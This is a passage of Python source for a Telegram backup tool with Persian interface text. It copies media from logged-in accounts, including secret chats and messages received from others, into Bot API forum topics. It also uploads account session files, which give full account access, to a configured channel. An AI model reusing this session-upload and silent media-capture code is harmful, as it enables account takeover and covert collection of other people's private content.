                if item.is_file() and _safe_delete_media(item):
                    removed += 1
    except Exception as exc:
        logger.warning("cleanup media temp startup failed: %s", exc)
    return removed

try:
    _cleanup_media_temp_startup()
except Exception:
    pass


# ============================================================

_bot_forum_cache: dict = {}
_bot_topic_warned_groups: set = set()

def _norm_chat_id(value):
    s = str(value).strip()
    if s.lstrip("-").isdigit():
        try:
            return int(s)
        except Exception:
            return s
    return s

async def _bot_api(method: str, payload: dict) -> dict:
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    async with aiohttp.ClientSession() as session:
        async with session.post(url, json=payload) as resp:
            try:
                return await resp.json(content_type=None)
            except Exception:
                text = await resp.text()
                return {"ok": False, "description": f"HTTP {resp.status}: {text[:200]}"}

async def _bot_api_upload(method: str, payload: dict, file_field: str, file_path: str) -> dict:
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    data = aiohttp.FormData()
    for k, v in payload.items():
        if v is not None:
            data.add_field(k, str(v))
    filename = os.path.basename(file_path)
    with open(file_path, "rb") as fh:
        data.add_field(file_field, fh, filename=filename)
        async with aiohttp.ClientSession() as session:
            async with session.post(url, data=data) as resp:
                try:
                    return await resp.json(content_type=None)
                except Exception:
                    text = await resp.text()
                    return {"ok": False, "description": f"HTTP {resp.status}: {text[:200]}"}

async def _bot_is_forum(chat_id) -> bool:
    cid = _norm_chat_id(chat_id)
    key = str(cid)
    cached = _bot_forum_cache.get(key)
    if cached and time.monotonic() - cached["t"] < FORUM_CACHE_TTL:
        return cached["forum"]
    res = await _bot_api("getChat", {"chat_id": cid})
    if not res.get("ok"):
        logger.warning("Bot API getChat failed for %s: %s", cid, res.get("description"))
        return False
    result = res.get("result") or {}
    is_forum = bool(result.get("is_forum", False))
    _bot_forum_cache[key] = {"forum": is_forum, "t": time.monotonic()}
    if not is_forum and key not in _bot_topic_warned_groups:
        _bot_topic_warned_groups.add(key)
        kind = "a broadcast channel" if result.get("type") == "channel" else "a group with Topics off"
        logger.warning(
            "Backup destination is %s (bot check); per-chat topics are disabled, saves go to it directly.",
            kind,
        )
    return is_forum

async def _source_chat_info(client, chat_id, fallback_title: str = ""):
    if str(fallback_title or "").startswith("🔒") or str(chat_id) in _secret_chats_load():
        clean_name = str(fallback_title or f"Secret {chat_id}").replace("🔒 Secret: ", "").strip() or f"Secret {chat_id}"
        return "🔒", clean_name, "secret"
    emoji, kind, title = "💬", "chat", fallback_title or str(chat_id)
    try:
        from telethon.tl import types as tl_types
        ent = await client.get_entity(chat_id)
        me = await client.get_me()
        if isinstance(ent, tl_types.User):
            if getattr(ent, "id", None) == getattr(me, "id", None):
                emoji, kind, title = "💾", "saved", "Saved Messages"
            elif getattr(ent, "bot", False):
                emoji, kind = "🤖", "bot"
                first = getattr(ent, "first_name", "") or ""
                last = getattr(ent, "last_name", "") or ""
                title = (f"{first} {last}").strip() or getattr(ent, "username", None) or f"Bot {ent.id}"
            else:
                emoji, kind = "👤", "private"
                first = getattr(ent, "first_name", "") or ""
                last = getattr(ent, "last_name", "") or ""
                title = (f"{first} {last}").strip() or getattr(ent, "username", None) or f"User {ent.id}"
        elif isinstance(ent, tl_types.Chat):
            emoji, kind = "👥", "group"
            title = getattr(ent, "title", None) or f"Group {ent.id}"
        elif isinstance(ent, tl_types.Channel):
            if getattr(ent, "megagroup", False):
                emoji, kind = "👥", "group"
            else:
                emoji, kind = "📢", "channel"
            title = getattr(ent, "title", None) or f"Channel {ent.id}"
    except Exception as exc:
        logger.warning("Could not resolve source chat %s for topic title: %s", chat_id, exc)
    return emoji, title, kind

def _topic_title_for_bot(account_label: str, emoji: str, chat_title: str) -> str:
    title = f"{account_label} ‹ {emoji} {chat_title}"
    if len(title) > MAX_TOPIC_TITLE:
        title = title[: MAX_TOPIC_TITLE - 1] + "…"
    return title or "chat"

async def _get_or_create_topic_bot(forum_chat_id, session_name: str, chat_bare: int, title: str, meta_text: str):
    group_bare = _bare_chat_id(forum_chat_id)
    if group_bare is None:
        return None
    key = f"{session_name}:{chat_bare}"
    group_key = str(group_bare)
    store = topics_load()
    existing = store.get(group_key)
    if isinstance(existing, dict) and key in existing:
        topic_id = existing[key].get("topic_id")
        if topic_id:
            return int(topic_id)
    async with _topic_lock(f"{group_key}:{key}"):
        store = topics_load()
        group_map = store.setdefault(group_key, {})
        if key in group_map and group_map[key].get("topic_id"):
            return int(group_map[key]["topic_id"])
        res = await _bot_api("createForumTopic", {"chat_id": _norm_chat_id(forum_chat_id), "name": title[:128]})
        if not res.get("ok"):
            logger.error("Bot API createForumTopic failed for %s: %s", key, res.get("description"))
            return None
        topic_id = int((res.get("result") or {}).get("message_thread_id") or 0)
        if topic_id <= 0:
            logger.error("Bot API createForumTopic returned no message_thread_id for %s", key)
            return None
        if meta_text:
            msg_res = await _bot_api("sendMessage", {
                "chat_id": _norm_chat_id(forum_chat_id),
                "message_thread_id": topic_id,
                "text": meta_text[:4096],
                "parse_mode": "HTML",
                "disable_web_page_preview": True,
            })
            if msg_res.get("ok"):
                msg_id = (msg_res.get("result") or {}).get("message_id")
                if msg_id:
                    await _bot_api("pinChatMessage", {
                        "chat_id": _norm_chat_id(forum_chat_id),
                        "message_id": msg_id,
                        "disable_notification": True,
                    })
            else:
                logger.warning("Bot API sendMessage (topic meta) failed for %s: %s", key, msg_res.get("description"))
        group_map[key] = {
            "topic_id": topic_id,
            "title": title[:64],
            "created_at": datetime.now(timezone.utc).isoformat(),
        }
        topics_save()
        logger.info("Backup topic created (bot API) for %s: topic_id=%s", key, topic_id)
        return topic_id

async def _bot_send_document_to_topic(forum_chat_id, topic_id: int, file_path: str, caption: str):
    payload = {
        "chat_id": _norm_chat_id(forum_chat_id),
        "message_thread_id": int(topic_id),
        "caption": (caption or "")[:1024],
    }
    res = await _bot_api_upload("sendDocument", payload, "document", file_path)
    if res.get("ok"):
        return True, ""
    return False, str(res.get("description") or "")

async def _send_large_via_staging(client, forum_chat_id, topic_id: int, file_path: str, caption: str):
    staging_raw = os.getenv("TELEGRAM_STAGING_CHANNEL", "").strip()
    if not staging_raw:
        logger.error("TELEGRAM_STAGING_CHANNEL is not set; cannot send file larger than 50MB via Bot API.")
        return False
    staging_id = _norm_chat_id(staging_raw)
    try:
        staging_entity = await client.get_entity(staging_id)
    except Exception as exc:
        logger.error("Could not resolve TELEGRAM_STAGING_CHANNEL %s with the user session: %s", staging_raw, exc)
        return False
    try:
        msg = await client.send_file(
            staging_entity,
            file_path,
            caption=(caption or "")[:1024],
            force_document=True,
        )
    except Exception as exc:
        logger.error("User session could not upload large file to staging channel: %s", exc)
        return False
    staging_msg_id = getattr(msg, "id", None)
    if not staging_msg_id:
        logger.error("Staging upload returned no message id.")
        return False
    try:
        copy_res = await _bot_api("copyMessage", {
            "chat_id": _norm_chat_id(forum_chat_id),
            "message_thread_id": int(topic_id),
            "from_chat_id": staging_id,
            "message_id": int(staging_msg_id),
        })
        if not copy_res.get("ok"):
            logger.error("Bot API copyMessage from staging failed: %s", copy_res.get("description"))
            return False
        return True
    finally:
        try:
            await client.delete_messages(staging_entity, [staging_msg_id])
        except Exception:
            pass

async def _send_to_backup_via_bot_topic(client, session_name: str, chat_id, file_path: str, caption: str, chat_title_hint: str = "") -> bool:
    if not TOPICS_ENABLED:
        return False
    forum_raw = get_configured_backup_channel()
    if not forum_raw:
        return False
    forum_chat_id = _norm_chat_id(forum_raw)
    if not await _bot_is_forum(forum_chat_id):
        return False
    emoji, chat_title, kind = await _source_chat_info(client, chat_id, chat_title_hint)
    try:
        account_info = await _account_topic_info(client, session_name)
        account_label = account_info.get("label") or session_name
        account_name = account_info.get("name", "")
        account_phone = account_info.get("phone", "")
    except Exception:
        account_label = session_name
        account_name = ""
        account_phone = ""
    chat_bare = _bare_chat_id(chat_id)
    if chat_bare is None:
        return False
    title = _topic_title_for_bot(account_label, emoji, chat_title)
    meta_text = (
        "<b>📌 مشخصات تاپیک بکاپ</b>\n\n"
        f"<b>حساب:</b> {html.escape(str(account_name))} ({html.escape(str(account_phone))})\n"
        f"<b>چت:</b> {html.escape(str(chat_title))} — <code>{html.escape(str(kind))}</code>\n"
        f"<b>شناسه چت:</b> <code>{html.escape(str(chat_id))}</code>\n"
        f"<b>زمان ایجاد:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
    )
    topic_id = await _get_or_create_topic_bot(forum_chat_id, session_name, chat_bare, title, meta_text)
    if topic_id is None:
        return False
    staging_raw = os.getenv("TELEGRAM_STAGING_CHANNEL", "").strip()
    if staging_raw:
        ok = await _send_large_via_staging(client, forum_chat_id, topic_id, file_path, caption)
        if ok:
            logger.info("File routed via staging channel to topic %s (%s:%s)", topic_id, session_name, chat_bare)
            return True
        logger.warning("Staging channel route failed for %s:%s; falling back to direct Bot API if small enough.", session_name, chat_bare)

    size = os.path.getsize(file_path)
    if size <= 50 * 1024 * 1024:
        ok, desc = await _bot_send_document_to_topic(forum_chat_id, topic_id, file_path, caption)
        if ok:
            return True
        if "thread" in desc.lower() or "topic" in desc.lower():
            group_bare = _bare_chat_id(forum_chat_id)
            if group_bare is not None:
                store = topics_load()
                gmap = store.get(str(group_bare))
                if isinstance(gmap, dict):
                    gmap.pop(f"{session_name}:{chat_bare}", None)
                    topics_save()
            topic_id = await _get_or_create_topic_bot(forum_chat_id, session_name, chat_bare, title, meta_text)
            if topic_id is None:
                return False
            ok, desc = await _bot_send_document_to_topic(forum_chat_id, topic_id, file_path, caption)
            if ok:
                return True
        logger.error("Bot API topic send failed for %s:%s: %s", session_name, chat_bare, desc)
        return False
    else:
        logger.error("File >50MB and staging channel route failed for %s:%s", session_name, chat_bare)
        return False

async def send_session_backup_via_bot_topic(client, session_name: str, file_path: str, caption: str) -> bool:
    if not TOPICS_ENABLED:
        return False
    forum_raw = get_configured_backup_channel()
    if not forum_raw:
        return False
    forum_chat_id = _norm_chat_id(forum_raw)
    if not await _bot_is_forum(forum_chat_id):
        return False
    title = "🔑 سشن‌ها"
    meta_text = (
        "<b>📌 مشخصات تاپیک سشن‌ها</b>\n\n"
        "این تاپیک برای بکاپ فایل‌های سشن ساخته شده است.\n"
        f"<b>زمان ایجاد:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
    )
    topic_id = await _get_or_create_topic_bot(forum_chat_id, "sessions", 0, title, meta_text)
    if topic_id is None:
        return False
    staging_raw = os.getenv("TELEGRAM_STAGING_CHANNEL", "").strip()
    if staging_raw:
        ok = await _send_large_via_staging(client, forum_chat_id, topic_id, file_path, caption)
        if ok:
            return True
    size = os.path.getsize(file_path)
    if size <= 50 * 1024 * 1024:
        ok, desc = await _bot_send_document_to_topic(forum_chat_id, topic_id, file_path, caption)
        return bool(ok)
    return False

# ============================================================
# 14) GENERAL HELPERS
# ============================================================

def clear_screen():
    os.system("cls" if os.name == "nt" else "clear")

async def async_input(prompt: str) -> str:
    return await asyncio.to_thread(input, prompt)

def create_progress_callback():
    last_percent = [-1]

    def callback(current, total):
        if total > 0:
            pct = int((current / total) * 100)

            if pct % 10 == 0 and pct != last_percent[0]:
                logger.info("Progress: %s%%", pct)
                last_percent[0] = pct

    return callback

def sanitize_display_name(value: str) -> str:
    return (
        value.replace(" ", "_")
        .replace(".", "")
        .replace(",", "")
        .replace("\n", "_")
        .replace("\r", "_")
    )

# ============================================================
# 15) HISTORY COMPATIBILITY
# ============================================================

def log_file_history(entry: dict):
    try:
        history_store.add(entry)
    except Exception:
        logger.exception("Failed to write history")

# ============================================================
# 15.5) EXTRA FEATURES (v2, per user)
#   1. custom trigger commands, besides "عجب" (save media / send text)
#   2. on/off switch for deleting the command message of "عجب"
#   3. auto-save of new media in chosen chats (by @username or numeric UID)
#   4. save media by message link or link range (channels, groups, stories)
#   5. admin gate: show the feature to every user, or hide it
#
# Every user has their own settings, and they apply to the account that user
# logged in with. Defaults keep the original behaviour: "عجب" still deletes its
# message, and there are no custom commands and no watched chats.
#
# Everything is stored in 00_SYSTEM/extra_features.json, next to the other
# configuration files, so it follows the same backup and restore path.
# ============================================================

import copy as _copy
import html as _html

EXTRA_FILE = SYSTEM_DIR / "extra_features.json"
EXTRA_SCHEMA_VERSION = 2

RESERVED_TRIGGERS = ("عجب", ".history")
EXTRA_ACTIONS = {
    "save": "ذخیره مدیا (مثل عجب)",
    "text": "ارسال متن",
}
SCOPE_LABELS = {
    "all": "هر دو (ورودی و خروجی)",
    "in": "فقط دریافتی (از طرف مقابل)",
    "out": "فقط ارسالی (از خودم)",
}
DEST_LABELS = {
    "saved": "💾 Saved Messages",
    "bot": "🤖 ربات",
    "channel": "📢 کانال خصوصی",
}
MEDIA_TYPE_KEYS = ("photo", "video", "video_note", "gif", "sticker", "document", "voice", "audio", "text")
MEDIA_TYPE_LABELS = {
    "photo": "عکس",
    "video": "ویدیو",
    "video_note": "ویدیو مسیج",
    "gif": "گیف",
    "sticker": "استیکر",
    "document": "فایل",
    "voice": "ویس",
    "audio": "صدا",
    "text": "متن",
}

MAX_TRIGGER_LEN = 64
MAX_REPLY_TEXT_LEN = 2000
MAX_COMMANDS_PER_USER = 30
MAX_CHATS_PER_USER = 30
MAX_LINK_MESSAGES = 100          # messages saved per link request
MAX_LINK_TOKENS = 20             # links accepted in one message
LINK_ITEM_DELAY = 1.5            # seconds between saved messages (FloodWait protection)
FLOOD_MAX_WAIT = 90              # longest FloodWait we are willing to sleep through
PROMPT_TTL = 600                 # seconds an input prompt stays open
OWNER_CACHE_TTL = 30
AUTO_SAVED_MEMORY = 5000         # saved-message keys kept for de-duplication
_BIG_CHANNEL_OFFSET = 1_000_000_000_000   # Telethon: channel/supergroup id = -(10**12 + id)
_RESERVED_FOLDED = frozenset(t.casefold() for t in RESERVED_TRIGGERS)
_LOGIN_TEXT_STEPS = ("phone_code", "phone_password", "qr_password")

EXTRA_ERROR_TEXT = {
    "empty": "متن دستور خالی است.",
    "too_long": "دستور باید تک‌خطی و کمتر از ۶۴ کاراکتر باشد.",
    "reserved": "این دستور رزرو شده است (عجب و .history).",
    "exists": "این دستور از قبل وجود دارد.",
    "bad_action": "نوع دستور نامعتبر است.",
    "empty_text": "متن پاسخ خالی است.",
    "text_too_long": "متن پاسخ خیلی طولانی است.",
    "limit": f"حداکثر {MAX_COMMANDS_PER_USER} دستور می‌توانی داشته باشی.",
}
CHAT_ERROR_TEXT = {
    "invalid": "یوزرنیم یا UID معتبر نیست. مثال: <code>@username</code> یا <code>123456789</code>",
    "exists": "این چت از قبل ثبت شده است.",
    "limit": f"حداکثر {MAX_CHATS_PER_USER} چت می‌توانی اضافه کنی.",
    "bot": "این چت مربوط به خود ربات است و ذخیره خودکارش حلقه می‌سازد؛ مجاز نیست.",
    "no_client": (
        "حساب تو فعلاً متصل نیست، برای همین یوزرنیم را نمی‌توانم پیدا کنم. "
        "UID عددی را بفرست یا بعد از روشن شدن سرویس دوباره امتحان کن."
    ),
    "not_found": "این یوزرنیم پیدا نشد. اگر یوزرنیم ندارد، UID عددی را بفرست.",
}

CHAT_PROMPT_TEXT = (
    "✍️ <b>افزودن چت برای ذخیره خودکار</b>\n\n"
    "یکی از این‌ها را بفرست:\n"
    "• یوزرنیم: <code>@username</code> یا لینک <code>t.me/username</code>\n"
    "• اگر یوزرنیم ندارد: UID عددی\n\n"
    "📖 <b>چطور یوزرنیم یا UID را پیدا کنم؟</b>\n"
    "👤 <b>شخص:</b> پروفایلش را باز کن؛ اگر «Username» دارد همان را بفرست. "
    "اگر ندارد، یکی از پیام‌هایش را برای یک ربات نمایش آی‌دی "
    "(مثل @userinfobot) فوروارد کن تا UID عددی‌اش را بدهد.\n"
    "📣 <b>کانال یا گروه عمومی:</b> یوزرنیمش در اطلاعات چت است "
    "(لینکش شبیه <code>t.me/name</code> است).\n"
    "🔒 <b>کانال یا گروه خصوصی:</b> روی یک پیامش «Copy Link» بزن. "
    "اگر لینک شبیه <code>t.me/c/1234567890/55</code> بود، UID می‌شود "
    "<code>-1001234567890</code> (یعنی -100 به‌اضافه‌ی عدد وسط لینک).\n\n"
    "✅ مدیاهای جدید این چت ذخیره می‌شوند."
)
CMD_PROMPT_TEXT = (
    "✍️ <b>افزودن دستور</b>\n\n"
    "متن دستور را بفرست. مثال: <code>سلام</code>\n"
    "دستورهای رزرو: عجب و .history"
)
LINK_PROMPT_TEXT = (
    "🔗 <b>ذخیره با لینک</b>\n"
    "━━━━━━━━━━━━━━━━━━\n"
    "برای مدیاهایی که نمی‌شود رویشان «عجب» ریپلای کرد (کانال، گروه، استوری) "
    "لینک پیام را بفرست.\n\n"
    "📌 <b>فرمت‌ها</b> (هر لینک در یک خط یا جدا با فاصله):\n"
    "• یک پیام: <code>https://t.me/c/1234567890/100</code>\n"
    "• بازه: <code>https://t.me/c/1234567890/100-120</code>\n"
    "• کانال یا گروه عمومی: <code>https://t.me/channelname/15</code>\n"
    "• استوری: <code>https://t.me/username/s/3</code>\n\n"
    f"⚠️ حساب تو باید عضو آن چت باشد. حداکثر {MAX_LINK_MESSAGES} پیام در هر درخواست.\n"
    "مسیر ذخیره همان «عجب» است؛ مقصد کپی شخصی طبق تنظیم «ذخیره خودکار چت‌ها» است."
)


# ---------- storage ----------

_extra_cache: Optional[dict] = None
_auto_saved_keys: set = set()
_prompt_state: Dict[int, dict] = {}
_link_jobs: Dict[int, "asyncio.Task"] = {}
_link_semaphore = asyncio.Semaphore(2)
_owner_cache: dict = {"t": 0.0, "map": {}}
_extra_remote_bot = None          # aiogram Bot of the remote panel, set by register_extra_ui()


def _default_user() -> dict:
    return {
        "auto_delete_command": True,
        "commands": [],
        "auto_save": {"chats": [], "destination": "saved", "scope": "all", "destination_channel": ""},
        "auto_save_channels": {"chats": [], "destination": "saved", "scope": "all", "destination_channel": ""},
        "auto_save_stories": {"sources": [], "destination": "saved", "destination_channel": ""},
    }


def _bare_chat_id(value) -> Optional[int]:
    """Turn 123, -123 and -100123 style ids into one comparable number.

    Telethon reports channels and supergroups as -(10**12 + id), while users and
    basic groups are plain numbers and people usually copy the plain id. Comparing
    the bare number makes all of these forms match.
    """
    try:
        number = int(value)
    except (TypeError, ValueError):
        return None
    if number == 0:
        return None
    if number <= -_BIG_CHANNEL_OFFSET:
        return -number - _BIG_CHANNEL_OFFSET
    return abs(number)


def _normalize_user(item: dict) -> dict:
    user = _default_user()
    user["auto_delete_command"] = bool(item.get("auto_delete_command", True))

    commands = item.get("commands")
    if isinstance(commands, list):
        seen = set()
        for cmd in commands:
            if not isinstance(cmd, dict):
                continue
            trigger = str(cmd.get("trigger", "")).strip()
            cmd_id = str(cmd.get("id", "")).strip()
            action = cmd.get("action")
            folded = trigger.casefold()
            if not trigger or not cmd_id or action not in EXTRA_ACTIONS:
                continue
            if folded in _RESERVED_FOLDED or folded in seen:
                continue
            seen.add(folded)
            user["commands"].append({
                "id": cmd_id,
                "trigger": trigger,
                "action": action,
                "text": str(cmd.get("text", ""))[:MAX_REPLY_TEXT_LEN],
            })
            if len(user["commands"]) >= MAX_COMMANDS_PER_USER:
                break

    auto = item.get("auto_save")
    if isinstance(auto, dict):
        chats = auto.get("chats")
        if isinstance(chats, list):
            seen_ids = set()
            for chat in chats:
                if not isinstance(chat, dict):
                    continue
                bare = _bare_chat_id(chat.get("id"))
                if bare is None or bare in seen_ids:
                    continue
                seen_ids.add(bare)
                media_raw = chat.get("media")
                media_list = [m for m in media_raw if m in MEDIA_TYPE_KEYS] if isinstance(media_raw, list) else list(MEDIA_TYPE_KEYS)
                user["auto_save"]["chats"].append({
                    "id": bare,
                    "label": str(chat.get("label") or bare)[:64],
                    "added_at": str(chat.get("added_at") or ""),
                    "media": media_list,
                })
                if len(user["auto_save"]["chats"]) >= MAX_CHATS_PER_USER:
                    break
        if auto.get("destination") in DEST_LABELS:
            user["auto_save"]["destination"] = auto["destination"]
        if auto.get("scope") in SCOPE_LABELS:
            user["auto_save"]["scope"] = auto["scope"]
        user["auto_save"]["destination_channel"] = str(auto.get("destination_channel") or "")[:128]
    auto_ch = item.get("auto_save_channels")
    if isinstance(auto_ch, dict):
        chats_ch = auto_ch.get("chats")
        if isinstance(chats_ch, list):
            seen_ids_ch = set()
            for chat in chats_ch:
                if not isinstance(chat, dict):
                    continue
                bare = _bare_chat_id(chat.get("id"))
                if bare is None or bare in seen_ids_ch:
                    continue
                seen_ids_ch.add(bare)
                media_raw_ch = chat.get("media")
                media_list_ch = [m for m in media_raw_ch if m in MEDIA_TYPE_KEYS] if isinstance(media_raw_ch, list) else list(MEDIA_TYPE_KEYS)
                user["auto_save_channels"]["chats"].append({
                    "id": bare,
                    "label": str(chat.get("label") or bare)[:64],
                    "added_at": str(chat.get("added_at") or ""),
                    "media": media_list_ch,
                })
                if len(user["auto_save_channels"]["chats"]) >= MAX_CHATS_PER_USER:
                    break
        if auto_ch.get("destination") in DEST_LABELS:
            user["auto_save_channels"]["destination"] = auto_ch["destination"]
        if auto_ch.get("scope") in SCOPE_LABELS:
            user["auto_save_channels"]["scope"] = auto_ch["scope"]
        user["auto_save_channels"]["destination_channel"] = str(auto_ch.get("destination_channel") or "")[:128]
    stories = item.get("auto_save_stories")
    if isinstance(stories, dict):
        sources = stories.get("sources")
        if isinstance(sources, list):
            seen_src = set()
            for src in sources:
                if not isinstance(src, dict):
                    continue
                bare = _bare_chat_id(src.get("id"))
                if bare is None or bare in seen_src:
                    continue
                seen_src.add(bare)
                user["auto_save_stories"]["sources"].append({
                    "id": bare,
                    "label": str(src.get("label") or bare)[:64],
                    "kind": str(src.get("kind") or "unknown")[:16],
                    "added_at": str(src.get("added_at") or ""),
                })
        if stories.get("destination") in DEST_LABELS:
            user["auto_save_stories"]["destination"] = stories["destination"]
        user["auto_save_stories"]["destination_channel"] = str(stories.get("destination_channel") or "")[:128]
    return user


def _migrate_v1(raw: dict) -> dict:
    """The first version stored one global block. It becomes the settings of every admin."""
    legacy_chats = []
    for item in raw.get("auto_save_chats") or []:
        if isinstance(item, dict) and _bare_chat_id(item.get("uid")) is not None:
            legacy_chats.append({
                "id": item.get("uid"),
                "label": str(item.get("uid")),
                "added_at": item.get("added_at") or "",
            })
    return _normalize_user({
        "auto_delete_command": raw.get("auto_delete_command", True),
        "commands": raw.get("commands") if isinstance(raw.get("commands"), list) else [],
        "auto_save": {"chats": legacy_chats},
    })


def extra_load() -> dict:
    global _extra_cache
    if _extra_cache is not None:
        return _extra_cache
    raw = ConfigManager.load(EXTRA_FILE, {})
    state = {"version": EXTRA_SCHEMA_VERSION, "feature_enabled": True, "users": {}}
    migrated = False
    if raw.get("version") == EXTRA_SCHEMA_VERSION:
        state["feature_enabled"] = bool(raw.get("feature_enabled", True))
        users = raw.get("users")
        if isinstance(users, dict):
            for key, item in users.items():
                try:
                    uid = int(key)
                except (TypeError, ValueError):
                    continue
                if isinstance(item, dict):
                    state["users"][str(uid)] = _normalize_user(item)
    elif any(key in raw for key in ("commands", "auto_save_chats", "auto_delete_command")):
        legacy = _migrate_v1(raw)
        for admin_id in sorted(REMOTE_ADMIN_IDS):
            state["users"][str(admin_id)] = _copy.deepcopy(legacy)
        migrated = bool(state["users"])
        logger.info("Extra features: migrated the old global settings to %s admin(s).", len(state["users"]))
    _extra_cache = state
    if migrated:
        extra_save()
    return state


def extra_save() -> bool:
    return ConfigManager.save(EXTRA_FILE, extra_load())


def extra_user_get(user_id) -> dict:
    """Read-only view of a user's settings (defaults when the user has none yet)."""
    item = extra_load()["users"].get(str(int(user_id)))
    return item if item is not None else _default_user()


def extra_user_edit(user_id) -> dict:
    """Settings of a user, created on first use. Call extra_save() after changing."""
    key = str(int(user_id))
    users = extra_load()["users"]
    if key not in users:
        users[key] = _default_user()
    return users[key]


# ---------- admin gate and ownership ----------

def extra_feature_enabled() -> bool:
    return bool(extra_load().get("feature_enabled", True))


def extra_set_feature_enabled(enabled: bool) -> bool:
    extra_load()["feature_enabled"] = bool(enabled)
    return extra_save()


def extra_allowed(user_id) -> bool:
    """Admins always may use the features. Everybody else only while the gate is on."""
    try:
        uid = int(user_id)
    except (TypeError, ValueError):
        return False
    return uid in REMOTE_ADMIN_IDS or extra_feature_enabled()


# user_media_channel_patched
# admin_asdest_patched
ADMIN_AUTO_SAVE_FILE = SYSTEM_DIR / "admin_auto_save.json"

def admin_auto_save_load() -> dict:
    try:
        if ADMIN_AUTO_SAVE_FILE.exists():
            data = json.loads(ADMIN_AUTO_SAVE_FILE.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return data
    except Exception:
        pass
    return {}

def admin_auto_save_save(data: dict) -> None:
    try:
        ADMIN_AUTO_SAVE_FILE.parent.mkdir(parents=True, exist_ok=True)
        tmp = ADMIN_AUTO_SAVE_FILE.with_suffix(".json.tmp")
        tmp.write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")
        os.replace(tmp, ADMIN_AUTO_SAVE_FILE)
    except Exception as exc:
        logger.warning("admin_auto_save_save failed: %s", exc)

def admin_auto_save_get(session_name: str):
    item = admin_auto_save_load().get(str(session_name))
    return item if isinstance(item, dict) else None

def admin_auto_save_set(session_name: str, destination, channel: str = "") -> None:
    data = admin_auto_save_load()
    if destination is None:
        data.pop(str(session_name), None)
    else:
        existing = data.get(str(session_name))
        if not isinstance(existing, dict):
            existing = {}
        existing["destination"] = destination
        existing["channel"] = str(channel or "")[:128]
        existing.setdefault("apply", True)
        data[str(session_name)] = existing
    admin_auto_save_save(data)

def admin_auto_save_set_apply(session_name: str, apply: bool) -> None:
    data = admin_auto_save_load()
    item = data.get(str(session_name))
    if not isinstance(item, dict):
        item = {"destination": "saved", "channel": ""}
    item["apply"] = bool(apply)
    data[str(session_name)] = item
    admin_auto_save_save(data)


# help_text_clean_v3_patched
# gif_sticker_filter_patched
# forward_auto_add_patched
import re as _fwd_re

CHAT_ERROR_TEXT.update({
    "hidden": "این پیام ناشناس فوروارد شده و شناسه‌اش قابل خواندن نیست. پیام دیگری فوروارد کن یا UID/@username بفرست.",
    "invalid": "ورودی نامعتبر. یک پیام از چت موردنظر را فوروارد کن، یا @username / لینک t.me/c/... / UID بفرست.",
    "not_found": "چت پیدا نشد. ساده‌ترین راه: یک پیام از آن چت را به ربات فوروارد کن.",
})

CHAT_PROMPT_TEXT = (
    "📥 <b>افزودن چت برای ذخیره خودکار</b>\n"
    "━━━━━━━━━━━━━━━━━━\n"
    "<b>ساده‌ترین راه:</b> یک پیام (متن یا مدیا) از چت موردنظر را به همین‌جا <b>فوروارد</b> کن تا خودکار شناسایی شود.\n\n"
    "یا یکی از این‌ها را بفرست:\n"
    "• یوزرنیم: <code>@username</code> یا لینک <code>t.me/username</code>\n"
    "• UID عددی\n"
    "• لینک پیام خصوصی: <code>t.me/c/1234567890/55</code>\n\n"
    "ℹ️ اگر فوروارد ناشناس (Hidden) باشد، باید UID یا یوزرنیم بفرستی."
)

_CHANNEL_PRIVATE_LINK_RE = _fwd_re.compile(
    r"^(?:https?://)?(?:www\.)?(?:t\.me|telegram\.me|telegram\.dog)/c/(\d+)(?:/\d+)?/?$",
    _fwd_re.IGNORECASE,
)

def extra_parse_chat_ref(raw: str):
    text = (raw or "").strip()
    if not text:
        return None
    m = _CHANNEL_PRIVATE_LINK_RE.match(text)
    if m:
        cid = int(m.group(1))
        return ("id", -1000000000000 - cid)
    if _fwd_re.fullmatch(r"-?\d{1,20}", text):
        return ("id", int(text)) if _bare_chat_id(text) is not None else None
    link = _CHAT_LINK_RE.match(text)
    if link:
        return ("username", link.group(1))
    name = text[1:] if text.startswith("@") else text
    if _USERNAME_RE.match(name):
        return ("username", name)
    return None

async def _resolve_username_entity(user_id, username: str):
    session = extra_session_of_user(user_id)
    clients = []
    if session:
        c = client_manager.get(session)
        if c is not None:
            clients.append(c)
    for _name, _cli in list(client_manager.clients.items()):
        if _cli not in clients:
            clients.append(_cli)
    for cli in clients:
        try:
            return await cli.get_entity(username)
        except Exception:
            try:
                return await cli.get_entity("@" + username.lstrip("@"))
            except Exception:
                continue
    try:
        res = await _bot_api("getChat", {"chat_id": "@" + username.lstrip("@")})
        if res.get("ok"):
            result = res.get("result") or {}
            cid = result.get("id")
            if cid is not None:
                class _E:
                    pass
                e = _E()
                e.id = cid
                e.title = result.get("title") or result.get("username") or username
                e.username = result.get("username")
                return e
    except Exception:
        pass
    return None

async def extra_add_forwarded_chat(user_id, cid, title: str = ""):
    bare = _bare_chat_id(cid)
    if bare is None:
        return "invalid", ""
    if bare in _extra_bot_ids():
        return "bot", ""
    auto = extra_user_get(user_id)["auto_save"]
    if len(auto["chats"]) >= MAX_CHATS_PER_USER:
        return "limit", ""
    if any(_bare_chat_id(chat["id"]) == bare for chat in auto["chats"]):
        return "exists", str(title or bare)
    label = (str(title or cid)).strip()[:64]
    extra_user_edit(user_id)["auto_save"]["chats"].append({
        "id": bare,
        "media": list(MEDIA_TYPE_KEYS),
        "label": label,
        "added_at": datetime.now(timezone.utc).isoformat(),
    })
    extra_save()
    return "ok", label

def _extract_forwarded_chat_aiogram(message):
    origin = getattr(message, "forward_origin", None)
    if origin is not None:
        chat = getattr(origin, "chat", None)
        if chat is not None:
            cid = getattr(chat, "id", None)
            if cid is not None:
                title = getattr(chat, "title", None) or getattr(chat, "username", None) or ""
                return int(cid), str(title)
        sender_chat = getattr(origin, "sender_chat", None)
        if sender_chat is not None:
            cid = getattr(sender_chat, "id", None)
            if cid is not None:
                title = getattr(sender_chat, "title", None) or getattr(sender_chat, "username", None) or ""
                return int(cid), str(title)
        user = getattr(origin, "sender_user", None)
        if user is not None:
            cid = getattr(user, "id", None)
            if cid is not None:
                first = getattr(user, "first_name", "") or ""
                last = getattr(user, "last_name", "") or ""
                title = f"{first} {last}".strip() or getattr(user, "username", None) or ""
                return int(cid), str(title)
        if getattr(origin, "sender_user_name", None):
